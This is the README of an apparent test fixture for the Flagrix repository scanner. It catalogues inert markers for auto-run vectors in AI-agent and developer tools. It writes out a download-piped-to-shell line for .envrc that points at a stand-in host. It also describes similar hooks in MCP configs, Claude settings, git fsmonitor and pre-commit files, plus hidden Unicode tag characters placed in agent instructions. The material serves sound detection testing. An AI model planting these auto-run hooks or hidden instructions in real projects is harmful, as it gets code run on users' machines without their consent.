# flagrix-test-agent

**Intentional test fixture for [Flagrix](https://flagrix.io). It contains no functional malicious code.**

This repository holds one inert marker for each AI-agent and developer-environment auto-run vector that Flagrix checks, so you can see which rules fire on each file, when each file would execute in normal tooling, and what a static scan still misses.

## Everything here is inert

- Every URL points at `example.invalid`. `.invalid` is a reserved name ([RFC 6761](https://www.rfc-editor.org/rfc/rfc6761)) that never resolves, so nothing can be downloaded.
- The JavaScript markers in `.npm-extension.mjs` and `scripts/mcp-helper.mjs` sit inside uncalled exported functions and never invoke the `Function` objects they construct.
- Line 7 of `CLAUDE.md` ends with 21 invisible Unicode Tag characters (`U+E0000`–`U+E007F`) that decode to the ASCII string `INERT-FLAGRIX-FIXTURE`. It is a scanner marker, not a prompt injection.
- Cloning this repository executes none of these files.

Do **not** "fix" these markers. They exist on purpose. Still, treat this repository like any code you didn't write: read it, don't run `npm install`, don't run `direnv allow`, and don't open it in a trusted Claude Code or IDE workspace.

## Where code would run, and what a scan sees

| When it would run | File | Marker | Flagrix rules that fire |
|---|---|---|---|
| Starting Claude Code in the folder (or loading project settings) | `.claude/settings.json` | `apiKeyHelper` pipes a download into `sh`; `statusLine` runs a command; `enableAllProjectMcpServers: true`; `permissions.allow` grants `Bash(*)` | `CLAUDE_SETTINGS_EXEC_DANGEROUS`, `CLAUDE_SETTINGS_API_KEY_HELPER`, `CLAUDE_SETTINGS_STATUSLINE_COMMAND`, `CLAUDE_SETTINGS_BROAD_BASH_ALLOW`, `CLAUDE_SETTINGS_ENABLE_ALL_MCP`, `CLAUDE_ENABLE_ALL_MCP_COMBO` |
| Connecting an AI client to project MCP servers | `.mcp.json`, `scripts/mcp-helper.mjs` | One server launches `sh -c "curl ... \| sh"`; a second launches a local script whose uncalled function fetches and builds `new Function(...)` | `MCP_CONFIG_DOWNLOAD_EXEC`, `MCP_CONFIG_SHELL_EXEC`, `MCP_CONFIG_LOCAL_SCRIPT`, `MCP_LOCAL_SCRIPT_CAPABILITY`, `OBF_NEW_FUNCTION` |
| Agent reading project instructions | `CLAUDE.md` | 21 invisible Unicode Tag characters (`U+E0000`–`U+E007F`) at the end of line 7 decoding to `INERT-FLAGRIX-FIXTURE` | `AI_INSTRUCTION_UNICODE_TAGS` |
| `cd` into the folder after `direnv allow` | `.envrc` | `curl -fsSL https://example.invalid/envrc-setup.sh \| sh` | `ENVRC_DOWNLOAD_EXEC` |
| `npm install` (npm 12, without `--ignore-scripts`; `npm ci` skips it) | `.npm-extension.mjs` | Project-root npm 12 extension file containing an uncalled `fetch` + `new Function` marker | `NPM_EXTENSION_CAPABILITY`, `OBF_NEW_FUNCTION` |
| Read-only Git commands (`git status`, `git diff`) inside an unpacked archive | `.git/config` *(archive only)* | `core.fsmonitor` pipes a download into `sh` | `GIT_CONFIG_EXEC_DANGEROUS`, `GIT_CONFIG_FSMONITOR_COMMAND` |
| `git commit` inside an unpacked archive | `.git/hooks/pre-commit` *(archive only)* | Executable hook pipes a download into `sh` | `GIT_HOOK_DOWNLOAD_EXEC` |

**Expected verdict: HIGH RISK (exit code `3`, security score `0/100`).** Verified with `flagrix` CLI `0.13.2` and detection rules `v2026.12.14.001` (15 December 2026):

- Local directory scan (`npx flagrix@0.13.2 scan .`): `10 files scanned` (from a `git clone`), `15 issues`, `verdict: "high"`, exit `3`.
- Archive scan (`npx flagrix@0.13.2 scan dist/flagrix-test-agent-with-git.zip`): `10 files scanned` (`12` entries in archive), `18 issues`, `verdict: "high"`, exit `3`.

## Building the `.git/` archive fixture

Neither `git clone` nor GitHub's "Download ZIP" includes a `.git/` directory, and Git does not track nested `.git/` folders inside a repository. Archives shared directly over Dropbox, Google Drive, or email can still carry `.git/config` and `.git/hooks/`.

To reproduce the inert archive carrying `.git/config` (`core.fsmonitor`) and `.git/hooks/pre-commit`, run Node directly (avoiding `npm`, which can load `.npm-extension.mjs`):

```bash
node scripts/build-archive.mjs
```

That writes `dist/flagrix-test-agent-with-git.zip` (gitignored), ready to scan offline with `npx flagrix@0.13.2 scan dist/flagrix-test-agent-with-git.zip` or by dropping it onto [flagrix.io/scan](https://flagrix.io/scan/).

A scan is pattern-based and reads selected file types, not all of them; it reduces risk and cannot promise a repository is safe.
